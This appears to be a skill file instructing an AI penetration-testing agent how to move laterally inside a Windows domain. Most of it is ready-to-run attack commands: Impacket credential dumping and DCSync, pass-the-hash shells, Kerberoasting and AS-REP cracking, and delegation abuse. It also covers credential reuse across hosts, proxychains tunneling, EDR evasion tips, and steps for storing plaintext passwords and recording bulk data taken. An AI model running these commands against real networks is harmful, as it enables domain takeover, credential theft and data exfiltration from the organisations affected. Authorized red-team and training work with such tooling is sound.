---
name: lateral-movement
description: Internal lateral movement and privilege escalation: the Impacket suite (PtH/PsExec/WMI/DCOM/Kerberos/credential dumping) plus enum4linux/smbclient information enumeration
whenToUse: Already inside the internal network; existing credentials or hashes must be used to reach other hosts, enumerate the domain, dump credentials, or find the domain-controller path
role: internal
enabled: true
---

# Internal lateral movement and privilege escalation (Impacket suite)

After obtaining one machine and internal reachability, **moving laterally to more hosts** (`server-host`) and **finding the domain controller/core systems** (`central-system`)
is the main line of the internal stage. This machine already has **61 `impacket-*` commands** (shipped with Kali), the workhorse toolset for this stage.

## Local tools

| Tool | Path | Purpose |
| --- | --- | --- |
| Impacket suite | `/usr/bin/impacket-*` (61 commands) | protocol-level lateral movement, credential dumping, Kerberos attacks |
| enum4linux | `/usr/bin/enum4linux` | SMB/domain information enumeration (users, shares, policy) |
| smbclient | `/usr/bin/smbclient` | browse and read/write shares |
| nbtscan | `/usr/bin/nbtscan` | NetBIOS name scanning |
| proxychains4 | `/usr/bin/proxychains4` | reach the internal network through a tunnel (**only with an `-f` temporary config**) |

## 0. What to do first (information decides the play)

```bash
# 1) see what I have (credentials/hashes/domain information)
#    credential_list / access_list / asset_query
# 2) enumerate the domain environment (once a domain account exists)
impacket-GetADUsers <domain>/<user>:<pass> -dc-ip <DC_IP> -all
impacket-GetADComputers <domain>/<user>:<pass> -dc-ip <DC_IP>
enum4linux -a <target>               # users/shares/policy enumerated even without credentials

# 3) shares and files
smbclient -L //<target> -N                                  # list shares over a null session
smbclient //<target>/<share> -U <user>%<pass>                # read a share
impacket-smbclient <domain>/<user>:<pass>@<target>           # interactive: cd/ls/get/put
```

**Internal scanning still uses gogo/fscan** (skills `gogo-intranet` / `fscan-intranet`) — this skill covers "how to move once you are in".

## 1. Credential dumping (top priority after taking a machine)

```bash
# 1) remote dump of SAM/LSA/SECRETS (needs admin credentials)
impacket-secretsdump <domain>/<user>:<pass>@<target>
impacket-secretsdump -hashes :<NThash> <domain>/<user>@<target>    # dump directly with the hash

# 2) local SAM only
impacket-secretsdump -sam sam.hive -system system.hive LOCAL

# 3) DCSync (with domain admin/replication rights, take every hash in the domain) — the key step straight to the DC
impacket-secretsdump <domain>/<admin>:<pass>@<DC_IP> -just-dc

# 4) grab plaintext/tickets: pair with a target-side tool (mimikatz, for example) or lsassy
#    once hashes are in hand, crack offline with credential-attack or go straight to PtH (below)
```

**Handling the output**: `credential_add` each dumped `NTLM` hash (`source=credential dumping`;
plaintext passwords go in `secret_value`, hashes go in `note` or `secret_value` with the type marked), and keep the files under `runs/`.

## 2. Pass-the-Hash (PtH: move laterally without cracking)

```bash
# command execution
impacket-psexec  -hashes :<NThash> <domain>/<user>@<target>          # interactive SYSTEM shell (noisy)
impacket-wmiexec -hashes :<NThash> <domain>/<user>@<target>          # semi-interactive, less noise (recommended)
impacket-atexec  -hashes :<NThash> <domain>/<user>@<target> "whoami" # single command, quietest
impacket-smbexec -hashes :<NThash> <domain>/<user>@<target>          # execute through a service

# fetch files
impacket-smbclient -hashes :<NThash> <domain>/<user>@<target>

# databases
impacket-mssqlclient -hashes :<NThash> <domain>/<user>@<target>
```

**psexec drops a service, is noisy and may be caught by AV**; prefer `wmiexec`/`atexec`.

## 3. Kerberos attacks (when a domain exists)

```bash
# 1) username enumeration + AS-REP capture (no password needed; find accounts without pre-auth)
impacket-GetNPUsers <domain>/ -usersfile runs/users.txt -dc-ip <DC_IP> -format hashcat -outputfile runs/asrep.txt
hashcat -m 18200 runs/asrep.txt /usr/share/wordlists/rockyou.txt      # offline crack

# 2) Kerberoasting (find service accounts with an SPN, capture the TGS and crack offline)
impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <DC_IP> -request -outputfile runs/kerberoast.txt
hashcat -m 13100 runs/kerberoast.txt /usr/share/wordlists/rockyou.txt

# 3) ticket request and use
impacket-getTGT <domain>/<user>:<pass> -dc-ip <DC_IP>            # request a TGT → .ccache
export KRB5CCNAME=/path/to/user.ccache
impacket-wmiexec -k -no-pass <domain>/<user>@<target>            # move laterally with the ticket

# 4) delegation attacks (a privilege-escalation path inside the domain)
impacket-findDelegation <domain>/<user>:<pass> -dc-ip <DC_IP>
impacket-getST -spn <spn> -impersonate administrator <domain>/<user>:<pass>
```

## 4. Credential reuse (far faster than attacking; always try it first)

After taking any account or hash, **try it laterally first** instead of rushing to a new vulnerability:
1. Try the same password on other hosts (batched `wmiexec`) and other protocols (SMB/WinRM/RDP/SSH/MSSQL/MySQL);
2. Local administrator password reuse (machines imaged from the same image often share it) — **the highest-hit-rate move in internal lateral movement**;
3. Domain account → try every machine in the domain, shares, and the admin panels of OA/mail/bastion/ops platforms;
4. Hash → PtH to every reachable host (write a loop over `runs/hosts.txt`).

## 5. Tunnel pairing (when internal targets are not directly reachable)

```bash
# prefix every command with proxychains4 using a temporary config (never change the system config)
cat > runs/proxychains-1080.conf <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF

proxychains4 -f runs/proxychains-1080.conf impacket-wmiexec -hashes :<hash> <domain>/<user>@10.0.0.5
proxychains4 -f runs/proxychains-1080.conf enum4linux -a 10.0.0.6
# ⚠️ note: proxychains only proxies TCP; Kerberos UDP and some reverse-connection scenarios need chisel/frp port mapping
```

## 6. Discipline and boundaries

1. **Converge first**: the goal of the internal stage is the **core systems** (domain controller / bastion / ops platform / database cluster / code repository / backup system),
   not hitting every machine. Lateral movement is a means; the result is host privilege and access to the central systems.
2. **Noise control**: `psexec` drops a service and `secretsdump` touches LSASS, both of which EDR watches for;
   prefer `wmiexec`/`atexec`, control frequency, and never brute-force laterally across a whole segment.
3. **Do not lock yourself out**: domain accounts lock out after consecutive failures; reuse existing credentials first, and apply the rate-limit discipline from skill `credential-attack` when brute forcing.
4. **Destructive operations are forbidden**: do not stop services, do not change system configuration, do not delete logs (unless the exercise explicitly requires it and the user agrees).
5. **Register every new host**: `asset_add` (internal asset; `scope` is set to internal automatically),
   `access_add` on successful access, `credential_add` for credentials.

## 7. Output and recording (mandatory)

1. **Record every host reached laterally**: `access_add` + `chain_add`, with `evidence` stating
   "source host → target host:port | which credential/hash | result" (e.g. `10.0.0.5 → 10.0.0.9:445 | PtH with the local admin hash | whoami=nt authority\system`).
2. **Record core systems**: reaching the domain controller/bastion/ops platform/database cluster → `access_add` + `chain_add`;
   taking bulk data → `vuln_add` + `chain_add`, and **the actual row count must be stated (≥1,000,000 rows counts as "bulk sensitive information")**.
3. **Record credentials**: `credential_add`, with `source` stated precisely (`credential dumping`/`Kerberoasting`/`AS-REP`/`credential reuse`/`offline crack`),
   `tool` holding the literal command, plaintext passwords in `secret_value`, file paths in `secret_ref`.
4. **Record access sessions**: `access_add` (`method=smb`/`wmi`/`pth`/`kerberos`/`ssh`/`rdp`).
5. `chain_add` every key action: `stage_code=internal` (getting privilege in the internal network) or `target` (taking the objective),
   with **`tool` holding the literal command** (including key flags such as `-hashes`, `-k -no-pass`, and the `proxychains4 -f ...` prefix),
   and `result` an output digest — the report must be reproducible from it.
6. **Backfill the knowledge base**: proven generic exploitation scripts with `poc_add` (with `category` + `engagement` + `asset_target` + `verified_note`, scrubbed).
